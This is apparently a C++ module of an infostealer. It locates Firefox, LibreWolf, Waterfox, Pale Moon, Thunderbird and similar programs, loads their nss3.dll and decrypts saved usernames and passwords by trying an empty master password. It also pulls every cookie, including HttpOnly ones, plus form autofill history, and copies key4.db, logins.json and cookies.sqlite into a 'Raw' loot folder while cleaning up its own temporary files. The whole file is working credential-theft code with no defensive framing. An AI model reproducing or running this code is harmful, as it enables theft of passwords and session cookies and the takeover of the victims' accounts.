#include "firefox.h"
#include "cfg.h"
#include "sqlite.h"
#include "util.h"

namespace vsp::firefox {

namespace {

// ------------------------------------------------------------------ NSS ABI
struct SECItem {
    int            type;
    unsigned char* data;
    unsigned int   len;
};

using NSS_Init_t          = int(*)(const char*);
using NSS_Shutdown_t      = int(*)();
using PK11_GetInternalKeySlot_t = void*(*)();
using PK11_FreeSlot_t     = void(*)(void*);
using PK11_Authenticate_t = int(*)(void*, int, void*);
using PK11SDR_Decrypt_t   = int(*)(SECItem*, SECItem*, void*);

struct Nss {
    HMODULE lib = nullptr;
    NSS_Init_t          init = nullptr;
    NSS_Shutdown_t      shutdown = nullptr;
    PK11_GetInternalKeySlot_t key_slot = nullptr;
    PK11_FreeSlot_t     free_slot = nullptr;
    PK11_Authenticate_t authenticate = nullptr;
    PK11SDR_Decrypt_t   decrypt = nullptr;

    bool load(const std::wstring& dir) {
        std::wstring path = fs::join(dir, L"nss3.dll");
        if (!fs::exists(path)) return false;

        lib = LoadLibraryExW(path.c_str(), nullptr, LOAD_WITH_ALTERED_SEARCH_PATH);
        if (!lib) return false;

        auto get = [&](const char* n) { return (void*)GetProcAddress(lib, n); };
        init         = (NSS_Init_t)get("NSS_Init");
        shutdown     = (NSS_Shutdown_t)get("NSS_Shutdown");
        key_slot     = (PK11_GetInternalKeySlot_t)get("PK11_GetInternalKeySlot");
        free_slot    = (PK11_FreeSlot_t)get("PK11_FreeSlot");
        authenticate = (PK11_Authenticate_t)get("PK11_Authenticate");
        decrypt      = (PK11SDR_Decrypt_t)get("PK11SDR_Decrypt");

        return init && shutdown && key_slot && authenticate && decrypt;
    }

    void unload() {
        if (lib) { FreeLibrary(lib); lib = nullptr; }
    }
};

// ---------------------------------------------------------------- json walk
// logins.json is machine-generated and flat; positional scraping is sufficient
// and avoids pulling a parser in.
std::string json_value_after(const std::string& j, const char* key, size_t from) {
    std::string needle = std::string("\"") + key + "\":\"";
    size_t p = j.find(needle, from);
    if (p == std::string::npos) return {};
    p += needle.size();
    std::string out;
    while (p < j.size() && j[p] != '"') {
        if (j[p] == '\\' && p + 1 < j.size()) { out += j[p + 1]; p += 2; continue; }
        out += j[p++];
    }
    return out;
}

std::string nss_decrypt(Nss& nss, void* slot, const std::string& b64) {
    if (b64.empty()) return {};

    Byte raw = b64_decode(b64);
    if (raw.empty()) return {};

    SECItem in{};
    in.type = 0;
    in.data = raw.data();
    in.len  = (unsigned)raw.size();

    SECItem out{};
    if (nss.decrypt(&in, &out, nullptr) != 0 || !out.data) return {};

    std::string plain((char*)out.data, out.len);
    if (out.data) free(out.data);
    return plain;
}

void harvest_logins(Nss& nss, void* slot, const std::wstring& profile_dir,
                    browsers::Sink& sink, const std::wstring& browser,
                    const std::wstring& label) {
    Byte raw;
    if (!fs::read_file(fs::join(profile_dir, L"logins.json"), raw, CFG_MAX_FILE_BYTES)) return;

    std::string json(raw.begin(), raw.end());
    size_t pos = 0;
    while ((pos = json.find("\"hostname\":\"", pos)) != std::string::npos) {
        std::string host = json_value_after(json, "hostname", pos);
        std::string user = nss_decrypt(nss, slot, json_value_after(json, "encryptedUsername", pos));
        std::string pass = nss_decrypt(nss, slot, json_value_after(json, "encryptedPassword", pos));

        if (!user.empty() || !pass.empty())
            sink.password(browser, label, widen(host), widen(user), widen(pass), "nss");

        pos += 10;
    }
}

void harvest_cookies(const std::wstring& profile_dir, browsers::Sink& sink,
                     const std::wstring& browser, const std::wstring& label,
                     const std::wstring& temp_root) {
    std::wstring tmp = fs::join(temp_root, rand_hex(5) + L".db");
    if (!fs::copy_shared(fs::join(profile_dir, L"cookies.sqlite"), tmp, CFG_MAX_FILE_BYTES)) return;
    VSP_DEFER(fs::remove_file(tmp));

    db::Db d;
    if (!d.open(tmp)) return;

    std::vector<db::Row> rows;
    if (!d.rows("SELECT host, name, value, path, expiry, isSecure, isHttpOnly "
                "FROM moz_cookies", rows, CFG_MAX_COOKIES))
        return;

    for (auto& row : rows) {
        if (row.size() < 7) continue;
        sink.cookie(browser, label, widen(row[0].as_text()), widen(row[1].as_text()),
                    widen(row[2].as_text()), widen(row[3].as_text()), row[4].num,
                    row[5].num != 0, row[6].num != 0, "plain");
    }
}

void harvest_forms(const std::wstring& profile_dir, browsers::Sink& sink,
                   const std::wstring& browser, const std::wstring& label,
                   const std::wstring& temp_root) {
    std::wstring tmp = fs::join(temp_root, rand_hex(5) + L".db");
    if (!fs::copy_shared(fs::join(profile_dir, L"formhistory.sqlite"), tmp, CFG_MAX_FILE_BYTES)) return;
    VSP_DEFER(fs::remove_file(tmp));

    db::Db d;
    if (!d.open(tmp)) return;

    std::vector<db::Row> rows;
    if (!d.rows("SELECT fieldname, value FROM moz_formhistory", rows, CFG_MAX_AUTOFILL)) return;

    for (auto& row : rows) {
        if (row.size() < 2) continue;
        sink.autofill(browser, label, widen(row[0].as_text()), widen(row[1].as_text()));
    }
}

} // namespace

std::vector<Family> families() {
    std::vector<Family> out;
    std::wstring ad = fs::app_data(), la = fs::local_appdata();
    std::wstring pf = fs::program_files(), pf86 = fs::program_files_x86();

    auto add = [&](const char* name, const std::wstring& install, const std::wstring& profiles) {
        if (install.empty() || profiles.empty()) return;
        if (!fs::exists(fs::join(install, L"nss3.dll"))) return;
        if (!fs::is_dir(profiles)) return;
        out.push_back({ widen(name), install, profiles });
    };

    add("firefox",    fs::join(pf, L"Mozilla Firefox"),
                      fs::join(ad, L"Mozilla\\Firefox\\Profiles"));
    add("firefox",    fs::join(pf86, L"Mozilla Firefox"),
                      fs::join(ad, L"Mozilla\\Firefox\\Profiles"));
    add("librewolf",  fs::join(pf, L"LibreWolf"),   fs::join(ad, L"LibreWolf\\Profiles"));
    add("waterfox",   fs::join(pf, L"Waterfox"),    fs::join(ad, L"Waterfox\\Profiles"));
    add("palemoon",   fs::join(pf, L"Pale Moon"),   fs::join(ad, L"Moonchild Productions\\Pale Moon\\Profiles"));
    add("basilisk",   fs::join(pf, L"Basilisk"),    fs::join(ad, L"Moonchild Productions\\Basilisk\\Profiles"));
    add("floorp",     fs::join(pf, L"Floorp"),      fs::join(ad, L"Floorp\\Profiles"));
    add("zen",        fs::join(pf, L"Zen"),         fs::join(ad, L"zen\\Profiles"));
    add("seamonkey",  fs::join(pf, L"SeaMonkey"),   fs::join(ad, L"Mozilla\\SeaMonkey\\Profiles"));
    add("thunderbird",fs::join(pf, L"Mozilla Thunderbird"),
                      fs::join(ad, L"Thunderbird\\Profiles"));
    add("firefox",    fs::join(la, L"Mozilla Firefox"), fs::join(ad, L"Mozilla\\Firefox\\Profiles"));

    return out;
}

std::vector<Profile> profiles(const Family& f) {
    std::vector<Profile> out;
    for (auto& child : fs::list_dir(f.profile_root, true)) {
        std::wstring dir = fs::join(f.profile_root, child);
        if (fs::exists(fs::join(dir, L"logins.json")) ||
            fs::exists(fs::join(dir, L"cookies.sqlite")) ||
            fs::exists(fs::join(dir, L"key4.db")))
            out.push_back({ dir, child });
        if (out.size() >= 20) break;
    }
    return out;
}

void harvest(const Family& f, browsers::Sink& sink) {
    auto profs = profiles(f);
    if (profs.empty()) return;

    std::wstring temp_root = fs::join(fs::temp_dir(), rand_hex(6));
    fs::ensure_dir(temp_root);
    VSP_DEFER(fs::remove_tree(temp_root));

    Nss nss;
    if (!nss.load(f.install_dir)) {
        sink.note(f.name + L": nss3.dll unavailable");
        return;
    }
    VSP_DEFER(nss.unload());

    for (auto& p : profs) {
        // Raw artifacts first, so they survive a NSS failure.
        std::wstring raw = fs::join(fs::join(fs::join(sink.root, L"Raw"), f.name), p.label);
        fs::ensure_dir(raw);
        for (auto* rel : { L"logins.json", L"key4.db", L"cookies.sqlite" })
            fs::copy_shared(fs::join(p.dir, rel), fs::join(raw, rel), CFG_MAX_FILE_BYTES);

        harvest_cookies(p.dir, sink, f.name, p.label, temp_root);
        harvest_forms(p.dir, sink, f.name, p.label, temp_root);

        std::string dir_narrow = narrow(p.dir);
        if (nss.init(dir_narrow.c_str()) != 0) {
            sink.note(f.name + L": NSS_Init failed for " + p.label);
            continue;
        }

        void* slot = nss.key_slot();
        if (!slot) { nss.shutdown(); continue; }

        // Empty password: succeeds unless the user set a master password.
        if (nss.authenticate(slot, 1, nullptr) != 0)
            sink.note(f.name + L": master password set, logins skipped for " + p.label);
        else
            harvest_logins(nss, slot, p.dir, sink, f.name, p.label);

        if (nss.free_slot) nss.free_slot(slot);
        nss.shutdown();
    }
}

} // namespace vsp::firefox